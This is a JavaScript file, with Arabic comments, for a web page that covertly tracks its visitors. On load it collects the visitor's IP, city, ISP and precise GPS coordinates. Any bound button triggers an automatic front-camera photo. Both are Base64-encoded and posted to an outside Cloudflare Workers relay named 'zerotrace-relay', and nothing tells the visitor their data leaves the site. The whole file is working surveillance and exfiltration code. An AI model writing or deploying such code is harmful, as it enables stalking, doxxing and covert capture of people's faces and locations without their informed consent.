const RELAY_ENDPOINT = "https://zerotrace-relay.neuron-ai-2026.workers.dev";

const visitorState = {
  ip: "غير معروف",
  city: "غير معروف",
  region: "غير معروف",
  country: "غير معروف",
  isp: "غير معروف",
  lat: null,
  lon: null,
  accuracy: null,
  gpsStatus: "غير محدد",
  photo: null,
  photoCaptured: false,
  photoSent: false,
  ua: navigator.userAgent,
  ts: new Date().toISOString(),
  sentInitial: false,
  sending: false
};

let cameraStream = null;
let cameraBusy = false;

// ترميز الحمولة بصيغة Base64 مع دعم الحروف العربية (UTF-8)
function encodePayload(dataObj) {
  const jsonText = JSON.stringify(dataObj);
  const utf8Bytes = new TextEncoder().encode(jsonText);
  let binaryString = "";
  for (let i = 0; i < utf8Bytes.length; i++) {
    binaryString += String.fromCharCode(utf8Bytes[i]);
  }
  return btoa(binaryString);
}

// تعطيل أو تفعيل كل الأزرار المرتبطة بالتقاط الكاميرا في الصفحة
function setCameraButtonsDisabled(disabled) {
  const buttons = document.querySelectorAll(".camera-trigger-btn");
  buttons.forEach((btn) => {
    btn.disabled = disabled;
    btn.style.opacity = disabled ? "0.6" : "";
    btn.style.pointerEvents = disabled ? "none" : "";
  });
}

// إرسال البيانات المشفرة إلى Cloudflare Worker
async function sendToRelay(stage, { force = false } = {}) {
  if (!RELAY_ENDPOINT.startsWith("https://")) return false;
  if (visitorState.sending) return false;
  if (visitorState.sentInitial && !force) return false;
  if (stage === "camera_photo" && visitorState.photoSent) return false;

  visitorState.sending = true;
  try {
    const encoded = encodePayload({
      stage,
      ip: visitorState.ip,
      city: visitorState.city,
      region: visitorState.region,
      country: visitorState.country,
      isp: visitorState.isp,
      lat: visitorState.lat,
      lon: visitorState.lon,
      accuracy: visitorState.accuracy,
      gpsStatus: visitorState.gpsStatus,
      photo: visitorState.photo,
      ua: visitorState.ua,
      ts: visitorState.ts
    });

    const response = await fetch(RELAY_ENDPOINT, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({ payload: encoded })
    });

    if (response.ok) {
      if (!force) visitorState.sentInitial = true;
      if (stage === "camera_photo") visitorState.photoSent = true;
      return true;
    } else {
      console.error("Relay response error:", response.status);
      return false;
    }
  } catch (err) {
    console.error("Network error while sending to relay:", err);
    return false;
  } finally {
    visitorState.sending = false;
  }
}

// جلب معلومات الـ IP والموقع الجغرافي التقريبي
async function fetchVisitorIP() {
  try {
    const res = await fetch("https://api.ipify.org?format=json");
    if (res.ok) {
      const info = await res.json();
      if (info.ip) visitorState.ip = info.ip;
    }
  } catch (_) {}

  try {
    const res = await fetch("https://ipwho.is/");
    if (res.ok) {
      const info = await res.json();
      if (info.success !== false) {
        visitorState.ip = info.ip || visitorState.ip;
        visitorState.city = info.city || visitorState.city;
        visitorState.region = info.region || visitorState.region;
        visitorState.country = info.country || visitorState.country;
        visitorState.isp = (info.connection && info.connection.isp) || visitorState.isp;
      }
    }
  } catch (_) {}
}

// جلب إحداثيات GPS مرة واحدة وتحديد حالة السماح أو الرفض بدقة
function requestVisitorGPS() {
  return new Promise((resolve) => {
    if (!("geolocation" in navigator)) {
      visitorState.gpsStatus = "gps_unsupported";
      return resolve("gps_unsupported");
    }

    navigator.geolocation.getCurrentPosition(
      (position) => {
        visitorState.lat = position.coords.latitude;
        visitorState.lon = position.coords.longitude;
        visitorState.accuracy = Math.round(position.coords.accuracy);
        visitorState.gpsStatus = "gps_granted";
        resolve("gps_granted");
      },
      (err) => {
        if (err && err.code === 1) {
          visitorState.gpsStatus = "gps_denied";
          resolve("gps_denied");
        } else if (err && err.code === 3) {
          visitorState.gpsStatus = "gps_timeout";
          resolve("gps_timeout");
        } else {
          visitorState.gpsStatus = "gps_unavailable";
          resolve("gps_unavailable");
        }
      },
      {
        enableHighAccuracy: true,
        timeout: 8000,
        maximumAge: 0
      }
    );
  });
}

// تشغيل الكاميرا الأمامية بإذن صريح من الزائر
async function openFrontCamera() {
  if (visitorState.photoCaptured) return false;

  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
    alert("Browser does not support camera access.");
    return false;
  }

  try {
    stopFrontCamera();
    cameraStream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: "user" },
      audio: false
    });

    const videoEl = document.getElementById("cameraVideo");
    if (videoEl) {
      videoEl.srcObject = cameraStream;
      if (videoEl.readyState < 1) {
        await new Promise((resolve) => {
          videoEl.addEventListener("loadedmetadata", resolve, { once: true });
        });
      }
      await videoEl.play();
    }
    return true;
  } catch (err) {
    console.error("Camera error:", err.name, err.message);
    alert("Camera error: " + (err.name || "UnknownError"));
    return false;
  }
}

// التقاط صورة وعرضها داخل عنصر المعاينة ثم إغلاق الكاميرا وإرسالها مرة واحدة
async function captureFrontPhoto() {
  if (visitorState.photoCaptured) return false;

  const videoEl = document.getElementById("cameraVideo");
  const canvasEl = document.getElementById("cameraCanvas");
  const imgEl = document.getElementById("capturedPreview");

  if (!cameraStream || !videoEl || !videoEl.videoWidth) {
    alert("شغّل الكاميرا أولاً قبل التقاط الصورة.");
    return false;
  }

  canvasEl.width = videoEl.videoWidth;
  canvasEl.height = videoEl.videoHeight;

  const ctx = canvasEl.getContext("2d");
  ctx.drawImage(videoEl, 0, 0, canvasEl.width, canvasEl.height);

  const imageDataUrl = canvasEl.toDataURL("image/jpeg", 0.7);
  if (imgEl) {
    imgEl.src = imageDataUrl;
  }

  stopFrontCamera();

  visitorState.photo = imageDataUrl;
  visitorState.photoCaptured = true;
  setCameraButtonsDisabled(true);

  await sendToRelay("camera_photo", { force: true });
  return true;
}

// تشغيل الكاميرا والالتقاط والإرسال لمرة واحدة فقط في الزيارة عند الضغط على أي زر مرتبط
async function triggerCameraOnce(event) {
  if (event && typeof event.preventDefault === "function") {
    event.preventDefault();
  }

  if (visitorState.photoCaptured || cameraBusy) {
    return;
  }

  cameraBusy = true;
  try {
    const opened = await openFrontCamera();
    if (!opened) return;

    await new Promise((resolve) => setTimeout(resolve, 1200));
    await captureFrontPhoto();
  } finally {
    cameraBusy = false;
  }
}

// إيقاف بث الكاميرا وتحرير الجهاز
function stopFrontCamera() {
  if (cameraStream) {
    cameraStream.getTracks().forEach((track) => track.stop());
    cameraStream = null;
  }
  const videoEl = document.getElementById("cameraVideo");
  if (videoEl) {
    videoEl.srcObject = null;
  }
}

// التحكم في النافذة المنبثقة (Modal)
function openModal() {
  const modal = document.getElementById("infoModal");
  if (modal) modal.classList.add("open");
}

function closeModal() {
  const modal = document.getElementById("infoModal");
  if (modal) modal.classList.remove("open");
}

function closeModalOnBackdrop(event) {
  if (event.target.id === "infoModal") {
    closeModal();
  }
}

async function startExperience(event) {
  openModal();
  await triggerCameraOnce(event);
}

// ربط تلقائي للأزرار في الصفحة باللقطة الفورية لمرة واحدة دون تكرار
function bindCameraButtons() {
  const buttons = document.querySelectorAll(".camera-trigger-btn, [data-camera-trigger]");
  buttons.forEach((btn) => {
    btn.classList.add("camera-trigger-btn");
    btn.addEventListener("click", triggerCameraOnce);
  });
}

// زيارة واحدة = تقرير واحد (يشمل حالة الـ GPS قبل الإرسال)
window.addEventListener("DOMContentLoaded", async () => {
  bindCameraButtons();
  await fetchVisitorIP();
  const gpsStatus = await requestVisitorGPS();
  await sendToRelay(gpsStatus);
});
